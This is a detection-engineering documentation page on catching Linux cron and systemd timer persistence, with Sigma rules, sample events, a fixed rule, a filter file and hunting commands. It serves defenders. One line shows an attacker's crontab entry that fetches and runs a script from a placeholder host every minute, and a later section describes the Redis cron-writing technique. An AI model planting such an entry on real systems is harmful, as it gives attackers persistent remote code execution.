# Cron and systemd timers

> Catch new crontabs, cron.d files and systemd timers written for persistence on Linux servers.

Source: https://detection.studio/docs/deeper/cron-persistence

> [!TIP] Page summary
> - Alert on file creation anywhere under `/var/spool/cron/`, `/etc/cron.*` and `/etc/crontab`, so both the Debian and the Red Hat spool layouts are covered.
> - Add `.timer` and `.service` files under any `systemd/system/` or `systemd/user/` directory, including `~/.config/systemd/user/`, which needs no root.
> - Exclude your package managers and configuration management by full binary path in a [filter file](https://detection.studio/docs/filtering).

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Linux file creation](https://detection.studio/docs/sources/linux-macos#linux-file-creation) | A program creates a new regular file through `open`, `openat` or `creat` | Sysmon for Linux event 11, which covers new files only, or an EDR sensor |

## Persistence without root

A web shell running as `www-data` can install its own way back in. Every user may own a crontab. The usual answer is one line, which runs without root and survives the next deploy:

```bash
(crontab -l; echo '* * * * * curl -s http://203.0.113.10/u.sh | sh') | crontab -
```

A more careful operator writes a systemd user timer instead. `systemctl --user enable` plus `loginctl enable-linger` keeps it running after logout, and fewer teams look in `~/.config/systemd/user/` than in `crontab -l`.

Cron jobs and systemd timers give you a common starting point. Both leave a file in a directory the scheduler reads. Use `file_event` from Sysmon for Linux or Elastic Defend to watch those directories. One rule catches the `crontab` command, a new file in `/etc/cron.d/` and a dropped timer unit, while a process rule has to guess every command that might write those files.

Lines appended to an existing file need a second source. Sysmon for Linux reports [new files only](https://detection.studio/docs/sources/linux-macos#linux-file-creation). Put an auditd `-p wa` watch on `/etc/crontab`, `/etc/cron.d/` and the other cron directories that your configuration management rarely touches, and alert on the watch's key next to this rule.

| Scheduler | Files the attacker writes | Who can write them |
| --- | --- | --- |
| User crontab | `/var/spool/cron/crontabs/<user>` on Debian and Ubuntu, `/var/spool/cron/<user>` on Red Hat | Any user, through `crontab` |
| System cron | `/etc/crontab`, `/etc/cron.d/*`, `/etc/cron.{hourly,daily,weekly,monthly}/*` | root |
| systemd system timer | `/etc/systemd/system/*.timer` and a matching `.service` | root |
| systemd user timer | `~/.config/systemd/user/*.timer` and a matching `.service` | Any user |

## Common rule failures

SigmaHQ's [New Cron File Created](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/file_event/file_event_lnx_susp_cron_file_created.yml), trimmed to its selections below, was written on Debian. Check how those selections fare on a mixed fleet by comparing the events from Ubuntu web servers with those from Red Hat database hosts.

```sigma live exercise focus="7-18"
title: New cron file created
logsource:
  product: linux
  category: file_event
detection:
  selection_cron_dirs:
    TargetFilename|startswith:
      - '/etc/cron.d/'
      - '/etc/cron.daily/'
      - '/etc/cron.hourly/'
      - '/etc/cron.monthly/'
      - '/etc/cron.weekly/'
      - '/var/spool/cron/crontabs/'
      - '/var/spool/cron/root'
  selection_cron_files:
    TargetFilename|contains: '/etc/crontab'
  condition: 1 of selection_*
level: low
```
```json events
[
  {"_expect": true, "_note": "A web shell installs a crontab for www-data on Ubuntu", "Image": "/usr/bin/crontab", "User": "www-data", "TargetFilename": "/var/spool/cron/crontabs/www-data", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker with root drops a file into cron.d", "Image": "/usr/bin/bash", "User": "root", "TargetFilename": "/etc/cron.d/0anacron-update", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "The same web shell technique on a Red Hat host, as the apache user", "Image": "/usr/bin/crontab", "User": "apache", "TargetFilename": "/var/spool/cron/apache", "Computer": "db02.contoso.com"},
  {"_expect": true, "_note": "An attacker writes a systemd user timer as the postgres account", "Image": "/usr/bin/bash", "User": "postgres", "TargetFilename": "/var/lib/pgsql/.config/systemd/user/pg-maint.timer", "Computer": "db02.contoso.com"},
  {"_expect": false, "_note": "dpkg upgrades logrotate and rewrites its daily cron script", "Image": "/usr/bin/dpkg", "User": "root", "TargetFilename": "/etc/cron.daily/logrotate", "Computer": "web01.contoso.com"}
]
```

The Red Hat crontab and the user timer both get through, while the `dpkg` upgrade alerts. Before reading on, try to fix the selections so the two missed events match, then decide where the `dpkg` exclusion belongs.

## How to fix it

> [!SUCCESS]- Show the answer
> Match the `/var/spool/cron/` prefix. It covers both layouts and every user, root included. Red Hat keeps user crontabs directly in that directory, one level higher than Debian. The systemd selection pairs a directory with a unit suffix, because `/etc/systemd/system/` also holds drop-in directories and symlinks that `systemctl enable` creates all day. Matching on `/systemd/user/` rather than a home directory matters because service accounts such as `postgres` have homes outside `/home`.

```sigma live focus="7-23"
title: Cron file or systemd timer created
id: 5a1f6c2e-8b3d-4e7a-9c40-2f6d8e1b3a75
logsource:
  product: linux
  category: file_event
detection:
  selection_cron_dirs:
    TargetFilename|startswith:
      - '/etc/cron.'
      - '/var/spool/cron/'
  selection_cron_files:
    TargetFilename: '/etc/crontab'
  selection_systemd_dir:
    TargetFilename|contains:
      - '/systemd/system/'
      - '/systemd/user/'
  selection_systemd_unit:
    TargetFilename|endswith:
      - '.timer'
      - '.service'
  condition: 1 of selection_cron_* or all of selection_systemd_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "A web shell installs a crontab for www-data on Ubuntu", "Image": "/usr/bin/crontab", "User": "www-data", "TargetFilename": "/var/spool/cron/crontabs/www-data", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker with root drops a file into cron.d", "Image": "/usr/bin/bash", "User": "root", "TargetFilename": "/etc/cron.d/0anacron-update", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "The same web shell technique on a Red Hat host, as the apache user", "Image": "/usr/bin/crontab", "User": "apache", "TargetFilename": "/var/spool/cron/apache", "Computer": "db02.contoso.com"},
  {"_expect": true, "_note": "An attacker writes a systemd user timer as the postgres account", "Image": "/usr/bin/bash", "User": "postgres", "TargetFilename": "/var/lib/pgsql/.config/systemd/user/pg-maint.timer", "Computer": "db02.contoso.com"},
  {"_expect": true, "_note": "An attacker with root adds a system timer and its service", "Image": "/usr/bin/cp", "User": "root", "TargetFilename": "/etc/systemd/system/systemd-netcheck.service", "Computer": "web01.contoso.com"},
  {"_expect": false, "_note": "systemctl enable creates a symlink directory for an existing unit", "Image": "/usr/bin/systemctl", "User": "root", "TargetFilename": "/etc/systemd/system/multi-user.target.wants", "Computer": "web01.contoso.com"},
  {"_expect": false, "_note": "dpkg upgrades logrotate and rewrites its daily cron script", "Image": "/usr/bin/dpkg", "User": "root", "TargetFilename": "/etc/cron.daily/logrotate", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker runs a copy of dpkg from /tmp to write a cron file", "Image": "/tmp/dpkg", "User": "root", "TargetFilename": "/etc/cron.d/dpkg-cleanup", "Computer": "web01.contoso.com"}
]
```
```yaml filter focus="8-14"
title: Package managers and Puppet write scheduler files
logsource:
  product: linux
  category: file_event
filter:
  rules:
    - 5a1f6c2e-8b3d-4e7a-9c40-2f6d8e1b3a75 # Cron file or systemd timer created
  selection:
    Image:
      - '/usr/bin/dpkg'
      - '/usr/bin/rpm'
      - '/usr/bin/dnf'
      - '/usr/bin/yum'
      - '/opt/puppetlabs/puppet/bin/ruby'
  condition: not selection
```

The filter matches the writer's full path, so the copy of `dpkg` in `/tmp` still alerts. The package-manager exclusion stays in the filter file rather than in the rule. SigmaHQ's own inline exclusion names four exact files and would need editing every time a package ships a new cron script. The prefix match also holds when Sysmon for Linux names the temporary file that `crontab` writes before renaming it into place. Both are in the same spool directory.

## Cron's own log line

Hosts without a file sensor still log a `REPLACE` line to syslog when `crontab` installs a new table. It goes to `/var/log/cron` on Red Hat and `/var/log/syslog` on Debian, and SigmaHQ's [Modifying Crontab](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/builtin/cron/lnx_cron_crontab_file_modification.yml) matches that keyword. It misses files dropped straight into `/etc/cron.d/` and every systemd timer, so treat it as the fallback for appliances that cannot run an agent.

## Severity and hunting

Keep the file rule at medium and add a second one at high with `User` values for web and database service accounts. If your fleet runs on Puppet or Ansible, a new crontab owned by root is routine. Baseline application jobs first. [Nextcloud's admin manual](https://docs.nextcloud.com/server/stable/admin_manual/configuration_server/background_jobs_configuration.html) runs its background jobs from the web server user's crontab.

For a one-off hunt across hosts without a file sensor, list what already exists:

```bash
# System timers and crontabs
systemctl list-timers --all
ls -la /var/spool/cron/ /var/spool/cron/crontabs/ 2>/dev/null

# User timers
find / -path '*/systemd/user/*.timer' 2>/dev/null
```

`list-timers` only shows user timers with `--user`, run as their owner. Read any entry that runs `curl`, `wget` or a file in `/tmp` or `/dev/shm` line by line.

## Hunting tips

A file dropped in a systemd generator directory needs no `.timer` suffix. A generator is a small program systemd runs at boot to write units. Elastic's [systemd timer hunt](https://github.com/elastic/detection-rules/blob/main/hunting/linux/queries/persistence_via_systemd_timers.toml) watches those directories, such as `/etc/systemd/system-generators/`. It also adds `/etc/systemd/user/`, `/run/systemd/system/` and `~/.local/share/systemd/user/`, which the timer rows above leave out. Elastic's `at` rule watches `/var/spool/cron/atjobs/` and `/var/spool/atjobs/`. The first sits under the spool prefix this page alerts on, the second doesn't.

The writer can be a server process instead of a shell. Elastic's [RedisRaider rule](https://github.com/elastic/detection-rules/blob/main/rules/network/persistence_potential_redis_config_set_cron_persistence.toml) describes attackers pointing an exposed Redis server's `CONFIG SET dir` at `/etc/cron.d` or `/var/spool/cron`, setting `dbfilename`, storing the payload with `SET` and flushing it with `BGSAVE`. On a file sensor that shows up as a cron file written by `redis-server`, so add a selection for writers like `redis-server` and your web server at critical, outside the filter file. Datadog's report says the campaign gave the key a short expiry, so the Redis data itself may hold nothing by the time you look.

## Prevention and testing

List the few service accounts that need a crontab in `/etc/cron.allow`, and `crontab` refuses the rest. It has no effect on systemd user timers. Keep the file rule on those directories.

```bash
echo root | sudo tee -a /etc/cron.allow
```

The fixed rule should alert on both [Atomic Red Team](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand) tests below, which run on Linux through PowerShell. They write `/etc/cron.d/persistevil` and a systemd service with its timer.

```powershell
Invoke-AtomicTest T1053.003 -TestGuids 078e69eb-d9fb-450e-b9d0-2e118217c846
Invoke-AtomicTest T1053.006 -TestGuids f4983098-bb13-44fb-9b2c-46149961807b
```

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [Cron - Add script to /etc/cron.d folder](https://detection.studio/labs/replay?test=T1053.003-3), 0:05 video | 2, up to medium |
| [Cron - Add script to /var/spool/cron/crontabs/ folder](https://detection.studio/labs/replay?test=T1053.003-4), 0:05 video | 2, up to medium |
| [Create Systemd Service and Timer](https://detection.studio/labs/replay?test=T1053.006-1), 0:18 video | 2, up to medium |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Linux Suspicious Cron Job Content](https://github.com/dcrowder252/threat-hunting-detections/blob/main/linux/scheduled-task-abuse/linux_suspicious_cron_content.yml) | dcrowder252/threat-hunting-detections | Children of `cron` running `curl`, `wget`, `base64` or files in `/tmp` and `/dev/shm`, so it fires on entries planted before your sensor (experimental) |
| [Linux Systemd Timer or Service Unit Created](https://github.com/dcrowder252/threat-hunting-detections/blob/main/linux/scheduled-task-abuse/linux_systemd_timer_created.yml) | dcrowder252/threat-hunting-detections | `.timer` and `.service` files in the system unit directories, with no user timers (experimental) |
| [Scheduled Cron Task/Job - Linux](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_schedule_task_job_cron.yml) | SigmaHQ/sigma | `crontab` loading a table from `/tmp/`, a process rule for hosts without file events |
| [Triple Cross eBPF Rootkit Default Persistence](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/file_event/file_event_lnx_triple_cross_rootkit_persistence.yml) | SigmaHQ/sigma | The TripleCross rootkit's `ebpfbackdoor` file in `cron.d` |
| [Linux System Cron Directory or File Modified](https://github.com/dcrowder252/threat-hunting-detections/blob/main/linux/scheduled-task-abuse/linux_cron_directory_modified.yml) | dcrowder252/threat-hunting-detections | System cron paths and the Debian spool with no exclusions, so baseline it first (experimental) |

## References

- [SigmaHQ: New Cron File Created](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/file_event/file_event_lnx_susp_cron_file_created.yml)
- [SigmaHQ: Modifying Crontab](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/builtin/cron/lnx_cron_crontab_file_modification.yml)
- [SigmaHQ: Systemd Service Creation](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/auditd/path/lnx_auditd_systemd_service_creation.yml)
- [Elastic: Systemd Timer Created](https://github.com/elastic/detection-rules/blob/main/rules/linux/persistence_systemd_scheduled_timer_created.toml)
- [ATT&CK T1053.003: Cron](https://attack.mitre.org/techniques/T1053/003/)
- [ATT&CK T1053.006: Systemd Timers](https://attack.mitre.org/techniques/T1053/006/)
- [Elastic Security Labs: Linux detection engineering, a primer on persistence mechanisms](https://www.elastic.co/security-labs/primer-on-persistence-mechanisms)
- [Elastic Security Labs: Linux detection engineering, a sequel on persistence mechanisms](https://www.elastic.co/security-labs/sequel-on-persistence-mechanisms)
- [Datadog Security Labs: RedisRaider, weaponizing misconfigured Redis](https://securitylabs.datadoghq.com/articles/redisraider-weaponizing-misconfigured-redis/)
- [Elastic: Persistence via Systemd (Timers) hunt](https://github.com/elastic/detection-rules/blob/main/hunting/linux/queries/persistence_via_systemd_timers.toml)
